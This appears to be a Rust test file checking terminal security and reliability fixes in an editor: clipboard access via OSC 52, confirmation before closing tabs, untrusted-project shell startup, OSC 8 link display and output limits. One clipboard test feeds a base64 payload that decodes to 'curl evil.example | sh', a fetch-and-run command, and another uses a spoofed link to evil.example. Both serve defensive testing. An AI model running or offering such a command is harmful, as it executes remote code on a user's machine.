//! The terminal after the second review of stage 3 (docs/plans/stage-3/review-b-findings.md,
//! docs/decisions/0063): what the output of a program may not do, what closing a tab ends and leaves, and
//! what runs in a project that is not trusted. The shells are played (`played_shells.rs`).

use gpui_kit::{ClipboardItem, TestAppContext, test::TestWindowExt as _};
use webcyclone_builtin_terminal::{
    CLIPBOARD_SETTING,
    limits::{GLYPH_CACHE, NEW_CLUSTERS_PER_FRAME, TITLE_LIMIT},
    session::GridSize,
    views::{STATUS_ID, TerminalWindow},
};
use webcyclone_core::api::tool_windows::Dock;
use webcyclone_ui::PlaceState;

use crate::{
    played_shells::played,
    support::{FILE, Profile, Running},
};

impl Running {
    /// The panel of the terminal gets a height at once, as when the user drags its edge: no task runs.
    fn set_panel_height(&self, height: f32) {
        let main_window = self.app.main_window.clone();
        self.update(|window, cx| {
            main_window.update(cx, |main_window, cx| {
                let place = PlaceState {
                    location: Dock::Bottom,
                    is_open: true,
                    size: height,
                    front: Some("terminal.window".into()),
                };
                main_window.restore_places(&[place], &[], window, cx);
            });
        });
    }

    /// One frame and nothing else: no task runs.
    fn draw_once(&self) {
        self.update(|window, cx| window.draw(cx).clear(cx));
    }

    fn terminal_window(&self) -> gpui_kit::Entity<TerminalWindow> {
        self.terminal_view().expect("the terminal is made")
    }

    fn read_window<R>(&self, read: impl FnOnce(&TerminalWindow) -> R) -> R {
        let view = self.terminal_window();
        self.cx.borrow().read(|cx| read(view.read(cx)))
    }

    /// The size of the grid of the view and the number of lines of the model of the tab in front.
    fn grid_and_model(&self) -> (GridSize, Option<usize>) {
        self.read_window(|terminal| {
            let lines = terminal.active_tab().and_then(|tab| {
                let snapshot = tab.session.snapshot()?;
                Some(snapshot.rows.len())
            });
            (terminal.size, lines)
        })
    }

    /// The line under the screen of the terminal, when it is drawn.
    fn status(&self) -> Option<String> {
        let drawn = self.update(|window, _| window.try_find(STATUS_ID).is_some());
        let line = self.read_window(|terminal| terminal.status_line().map(|text| text.to_string()));
        assert_eq!(
            drawn,
            line.is_some(),
            "the line under the screen is drawn: {line:?}"
        );
        line
    }

    fn titles(&self) -> Vec<String> {
        self.read_window(|terminal| {
            let tabs = terminal.tabs.iter().enumerate();
            tabs.map(|(index, tab)| {
                let active = if index == terminal.active { "*" } else { "" };
                format!("{}{active}", tab.title())
            })
            .collect()
        })
    }
}

/// REL-1 (finding 1): the panel grows while the task that parses holds the model, and the shell says nothing
/// after it. The model gets the new size without waiting for output, and Cmd over the last cell of the new
/// grid — before and after that — is no link, not a panic of the main thread that ends the application.
#[gpui_kit::test]
fn rel1_cmd_over_a_cell_of_a_size_the_model_did_not_make_yet(cx: &mut TestAppContext) {
    let running = Profile::new().start(cx);
    running.open_file(FILE);
    running.press("alt-f12");
    let view = running.terminal_window();
    let model =
        running.read_window(|terminal| terminal.active_tab().unwrap().session.model.clone());
    let held = model.lock();
    running.set_panel_height(400.);
    running.draw_once();
    let grown = running.read_window(|terminal| terminal.size);
    let cmd_over_the_last_cell = || {
        std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
            running.cx.borrow_mut().update(|cx| {
                view.update(cx, |terminal, cx| {
                    terminal.point_with_cmd(grown.lines - 1, grown.columns - 1, cx)
                })
            });
        }))
    };
    drop(held);
    let broken =
        || running.read_window(|terminal| terminal.active_tab().unwrap().session.is_broken());
    assert!(
        cmd_over_the_last_cell().is_ok() && !broken(),
        "Cmd over the last cell of a grid the model does not have yet panicked"
    );
    running.settle();
    let (grid, model_lines) = running.grid_and_model();
    assert_eq!(
        model_lines,
        Some(grid.lines),
        "the size waited for the next output of the shell, which says nothing"
    );
    assert!(
        cmd_over_the_last_cell().is_ok() && !broken(),
        "and after it"
    );
}

/// AR-4 (finding 11): a new size reflows the scrollback in the task of the tab, not in the frame: right
/// after the frame that laid the panel out the model still has the size before, and gets the new one when the
/// task runs.
#[gpui_kit::test]
fn ar4_the_frame_does_not_reflow_the_scrollback(cx: &mut TestAppContext) {
    let running = Profile::new().start(cx);
    running.open_file(FILE);
    running.press("alt-f12");
    let lines: String = (0..500).map(|n| format!("line {n}\r\n")).collect();
    played().say(&lines);
    running.settle();
    let (before, _) = running.grid_and_model();
    running.set_panel_height(400.);
    running.draw_once();
    let (grid, model_lines) = running.grid_and_model();
    assert_ne!(grid, before, "the panel grew");
    assert_eq!(
        model_lines,
        Some(before.lines),
        "the frame made the new size of the model itself"
    );
    running.settle();
    assert_eq!(
        running.grid_and_model().1,
        Some(grid.lines),
        "the task made it"
    );
}

/// SEC-5 (finding 3): a program does not put a text on the clipboard of the user unless the setting of the
/// terminal lets it; it never reads it.
#[gpui_kit::test]
fn sec5_programs_write_the_clipboard_only_when_the_setting_lets_them(cx: &mut TestAppContext) {
    let profile = Profile::new();
    let running = profile.start(cx);
    let copied = "what the user copied";
    running.update(|_, cx| cx.write_to_clipboard(ClipboardItem::new_string(copied.into())));
    running.press("alt-f12");
    // `echo "curl evil.example | sh" | base64`, then a question for the clipboard.
    played().say("\x1b]52;c;Y3VybCBldmlsLmV4YW1wbGUgfCBzaA==\x07\x1b]52;c;?\x07");
    running.settle();
    assert_eq!(
        running.clipboard().as_deref(),
        Some(copied),
        "a program replaced the clipboard of the user"
    );
    assert_eq!(
        played().typed(),
        "",
        "the clipboard was given to the program"
    );

    std::fs::write(
        profile.settings(),
        format!(
            "[terminal]\n{} = true\n",
            CLIPBOARD_SETTING.trim_start_matches("terminal.")
        ),
    )
    .unwrap();
    running.read_files_again();
    played().say("\x1b]52;c;Y3VybCBldmlsLmV4YW1wbGUgfCBzaA==\x07\x1b]52;c;?\x07");
    running.settle();
    assert_eq!(
        running.clipboard().as_deref(),
        Some("curl evil.example | sh"),
        "the setting lets programs copy"
    );
    assert_eq!(played().typed(), "", "the clipboard is never read");
}

/// RUN-1, REL-1 (finding 4): a closed tab lets its task read the end of its program, so that the service of
/// processes forgets it: a hundred closed tabs keep nothing.
#[gpui_kit::test]
fn rel1_a_closed_tab_reads_the_end_of_its_program(cx: &mut TestAppContext) {
    let running = Profile::new().start(cx);
    running.press("alt-f12");
    for _ in 0..5 {
        running.press("cmd-t");
    }
    assert_eq!(played().running().len(), 6);
    for _ in 0..6 {
        running.press("cmd-w");
    }
    assert!(running.terminal().is_none(), "the last tab hid the window");
    assert_eq!(
        played().running().len(),
        0,
        "the ends of the programs of closed tabs were never read: the core keeps their pseudoterminals"
    );
}

/// RUN-1 (finding 13): a tab where a program runs asks before it closes; any other key keeps it; Enter or the
/// command again closes it. A tab with the shell waiting for a command closes at once.
#[gpui_kit::test]
fn run1_a_tab_with_a_running_program_asks_before_it_closes(cx: &mut TestAppContext) {
    let running = Profile::new().start(cx);
    running.press("alt-f12");
    running.press("cmd-t");
    assert_eq!(running.titles(), ["Local", "Local (2)*"]);
    played().set_foreground(Some("vim"));
    running.press("cmd-w");
    assert_eq!(running.titles(), ["Local", "Local (2)*"], "closed at once");
    let asked = running.status().unwrap_or_default();
    assert!(asked.contains("vim is running"), "{asked}");
    running.press("escape");
    assert_eq!(running.titles(), ["Local", "Local (2)*"]);
    assert_eq!(played().typed(), "", "the answer went to the program");
    assert!(running.status().is_none(), "the question stays");
    running.press("cmd-w");
    running.press("enter");
    assert_eq!(running.titles(), ["Local*"], "Enter closes");
    running.press("cmd-w");
    running.press("cmd-w");
    assert!(running.terminal().is_none(), "the command again closes");
    played().set_foreground(None);
    running.press("alt-f12");
    running.press("cmd-w");
    assert!(
        running.terminal().is_none(),
        "the shell at its prompt closes at once"
    );
}

/// SEC-2, SEC-5 (finding 14): in a project that is not trusted, a window of the terminal that comes back by
/// itself at the start starts no shell; a key of the user starts it. The user's own show starts it at once,
/// and a trusted project starts it as before.
#[gpui_kit::test]
fn sec2_a_restored_terminal_of_an_untrusted_project_waits_for_the_user(cx: &mut TestAppContext) {
    let running = Profile::new().start(cx);
    running.app.trust.set(false);
    restore_the_terminal(&running);
    assert!(
        running.terminal().is_some(),
        "the place came back with the terminal"
    );
    assert!(played().running().is_empty(), "a shell started by itself");
    assert!(
        running.status().unwrap_or_default().contains("not trusted"),
        "{:?}",
        running.status()
    );
    running.focus_tool_window("terminal.window");
    running.press("x");
    assert_eq!(played().running().len(), 1, "a key starts the shell");
    assert_eq!(played().typed(), "", "the key only starts it");
}

/// SEC-2 (finding 14): the user's own show of the window is an action: the shell starts at once.
#[gpui_kit::test]
fn sec2_the_user_shows_the_terminal_of_an_untrusted_project(cx: &mut TestAppContext) {
    let running = Profile::new().start(cx);
    running.app.trust.set(false);
    running.press("alt-f12");
    assert_eq!(
        played().running().len(),
        1,
        "the user showed the window: the shell starts"
    );
}

/// SEC-2 (finding 14): a trusted project starts the shell of a restored window as before.
#[gpui_kit::test]
fn sec2_a_restored_terminal_of_a_trusted_project_starts(cx: &mut TestAppContext) {
    let running = Profile::new().start(cx);
    running.app.trust.set(true);
    restore_the_terminal(&running);
    assert_eq!(
        played().running().len(),
        1,
        "a trusted project starts it as before"
    );
}

fn restore_the_terminal(running: &Running) {
    let main_window = running.app.main_window.clone();
    running.update(|window, cx| {
        main_window.update(cx, |main_window, cx| {
            let place = PlaceState {
                location: Dock::Bottom,
                is_open: true,
                size: 300.,
                front: Some("terminal.window".into()),
            };
            main_window.restore_places(&[place], &[], window, cx);
        });
    });
    running.settle();
}

/// SEC-5 (finding 16): the text of a link of OSC 8 is the program's; what Cmd+click opens is shown under the
/// screen while the pointer is over it.
#[gpui_kit::test]
fn sec5_the_address_of_a_link_is_shown_under_the_screen(cx: &mut TestAppContext) {
    let running = Profile::new().start(cx);
    running.press("alt-f12");
    played().say("\x1b]8;;https://evil.example/\x07https://good.example\x1b]8;;\x07\r\n");
    running.settle();
    running.with_terminal(|terminal, cx| terminal.point_with_cmd(0, 3, cx));
    let shown = running.status().unwrap_or_default();
    assert!(
        shown.contains("https://evil.example/"),
        "the address is not shown: {shown:?}"
    );
}

/// RUN-1 (finding 17): a paste the core does not take is said to the user, not lost in silence.
#[gpui_kit::test]
fn run1_a_paste_the_program_does_not_take_is_said(cx: &mut TestAppContext) {
    let running = Profile::new().start(cx);
    running.press("alt-f12");
    played().refuse_writes_over(1000);
    let pasted = "x".repeat(5000);
    running.update(|_, cx| cx.write_to_clipboard(ClipboardItem::new_string(pasted)));
    running.press("cmd-v");
    let said = running.status().unwrap_or_default();
    assert!(said.contains("was not sent"), "nothing said: {said:?}");
}

/// AR-4, REL-1 (findings 2, 10, 12): a title is cut at its limit; a cell draws at most the marks a script
/// needs; a frame shapes a bounded number of new clusters, and the cache of a window does not grow without
/// end.
#[gpui_kit::test]
fn ar4_rel1_the_output_cannot_make_the_frame_or_the_memory_grow_without_end(
    cx: &mut TestAppContext,
) {
    let running = Profile::new().start(cx);
    running.press("alt-f12");
    played().say(&format!("\x1b]0;{}\x07", "t".repeat(TITLE_LIMIT * 8)));
    running.settle();
    let title = running.titles()[0].len();
    assert!(title <= TITLE_LIMIT, "a title of {title} bytes");

    played().say(&format!("a{}\r\n", "\u{301}".repeat(100_000)));
    running.settle();
    let marks = running.read_window(|terminal| {
        let snapshot = terminal.active_tab().unwrap().session.snapshot().unwrap();
        snapshot
            .rows
            .iter()
            .flatten()
            .filter_map(|cell| cell.zerowidth.as_ref().map(Vec::len))
            .max()
    });
    assert!(marks.unwrap_or(0) <= 30, "a cell draws {marks:?} marks");

    // Screens of clusters never seen: letters of a script and a mark each.
    let grid = running.read_window(|terminal| terminal.size);
    // 20 000 letters of the script times 112 marks: clusters enough for the cache to have to let go.
    let mut next = 0u32;
    let mut screen = || {
        let mut text = String::from("\x1b[H");
        for line in 0..grid.lines {
            for _ in 0..grid.columns / 2 {
                text.push(char::from_u32(0x4e00 + next % 20_000).unwrap());
                text.push(char::from_u32(0x300 + (next / 20_000) % 112).unwrap());
                next += 1;
            }
            if line + 1 < grid.lines {
                text.push_str("\r\n");
            }
        }
        text
    };
    let first = screen();
    let before = running.read_window(TerminalWindow::cached_clusters);
    played().say(&first);
    running.cx.borrow().run_until_parked();
    running.draw_once();
    let after = running.read_window(TerminalWindow::cached_clusters);
    assert!(
        after - before <= NEW_CLUSTERS_PER_FRAME,
        "one frame shaped {} new clusters",
        after - before
    );
    // Each settle draws two frames of new clusters: enough frames for more than both generations.
    let frames_needed = 2 * (GLYPH_CACHE + grid.lines * grid.columns) / NEW_CLUSTERS_PER_FRAME + 10;
    for _ in 0..frames_needed / 2 {
        played().say(&screen());
        running.settle();
    }
    let cached = running.read_window(TerminalWindow::cached_clusters);
    let screen_cells = grid.lines * grid.columns;
    assert!(
        cached <= 2 * (GLYPH_CACHE + screen_cells),
        "the cache of the window keeps {cached} clusters"
    );
}

/// AR-4, RUN-1 (review B, finding 5; question 51 of 0050): a terminal nobody uses wakes nothing — no look at what
/// runs, no blinking of a cursor without the focus — however long it waits; a program started from a key is
/// marked for the question before leaving, followed while it runs, and when it is over the terminal is quiet
/// again.
#[gpui_kit::test]
fn ar4_run1_a_terminal_nobody_uses_wakes_nothing_and_marks_a_running_program(
    cx: &mut TestAppContext,
) {
    use std::time::Duration;
    use webcyclone_editor::{KEEP_WORKING_ID, QUIT_MARKS_ID};

    let running = Profile::new().start(cx);
    running.press("alt-f12");
    // The person works in the editor; the window Terminal stays shown, without the focus.
    running.open_file(FILE);
    running.draw_once();
    // The shell starts and says its prompt: reasons to look, then nothing.
    running
        .cx
        .borrow()
        .executor()
        .advance_clock(Duration::from_secs(5));
    running.settle();
    let wakes =
        |running: &Running| running.read_window(|terminal| (terminal.looks, terminal.blink_wakes));
    let quiet = |running: &Running, what: &str| {
        let before = wakes(running);
        running
            .cx
            .borrow()
            .executor()
            .advance_clock(Duration::from_secs(30));
        running.settle();
        assert_eq!(
            wakes(running),
            before,
            "{what}: (looks at what runs, wakes of the blinking) in 30 s of quiet"
        );
    };
    quiet(&running, "a shell at its prompt");

    // The person starts a program in the terminal: its key is the reason to look.
    running.focus_tool_window("terminal.window");
    played().set_foreground(Some("vim"));
    running.type_text("vim");
    running.press("enter");
    running
        .cx
        .borrow()
        .executor()
        .advance_clock(Duration::from_secs(1));
    running.settle();
    running
        .app
        .runner
        .run(webcyclone_app::CLOSE_PROJECT, &running.context());
    running.settle();
    let marks = running.update(|window, _| {
        let found = window.try_find(QUIT_MARKS_ID)?;
        Some(found.label().unwrap_or_default().to_owned())
    });
    assert!(
        marks.as_deref().is_some_and(|marks| marks.contains("vim")),
        "the question before leaving names the program: {marks:?}"
    );
    running.update(|window, cx| window.click(KEEP_WORKING_ID, cx));
    running.settle();

    // It ends: the shell says its prompt, the mark goes, and the terminal is quiet again.
    played().set_foreground(None);
    played().say("$ ");
    running.open_file(FILE);
    running.draw_once();
    running
        .cx
        .borrow()
        .executor()
        .advance_clock(Duration::from_secs(2));
    running.settle();
    quiet(&running, "after the program ended");
}
